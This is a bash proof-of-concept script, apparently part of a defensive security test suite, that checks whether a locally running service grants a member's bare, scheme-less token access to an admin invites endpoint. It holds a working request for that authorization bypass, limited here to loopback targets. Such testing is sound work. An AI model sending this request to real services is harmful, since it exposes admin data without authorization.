#!/usr/bin/env bash
# Blue case owasp-006: single-target PoC variant "schemeless_member_token".
# A member sends the bare token with no 'Bearer' scheme at all (N16: the
# credential reaches auth() unstripped, not a re-formatted Bearer header).
#
# Usage: schemeless_member_token.sh BASE_URL
# Attacks ONE already-running build once and prints exactly one line on stdout:
#   reproduced (exit 0) | not_reproduced (exit 1) | inconclusive (exit 2)
# Diagnostics go to stderr. Benign PoC only; loopback targets only
# (docs/RULES_OF_ENGAGEMENT.md).
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"
if ! [[ "$BASE" =~ $LOOPBACK_RE ]]; then
  echo "variant: BASE_URL must be a loopback base URL, e.g. http://127.0.0.1:4001" >&2
  verdict inconclusive
fi
BASE="${BASE%/}"
Q="'"
# Any HTTP response (whatever the status) means the service is reachable.
up() { curl -s -o /dev/null --max-time 5 "$BASE/"; }
req() { curl -s --max-time 10 "$@"; }
up || verdict inconclusive
ATTACK=$(req -H 'Authorization: tok_mallory' "$BASE/api/admin/invites") || verdict inconclusive
echo "$ATTACK" | grep -q '"invite_token":"inv_' && verdict reproduced
# No side effect: blocked only if the service is still reachable (not crashed).
up || verdict inconclusive
verdict not_reproduced
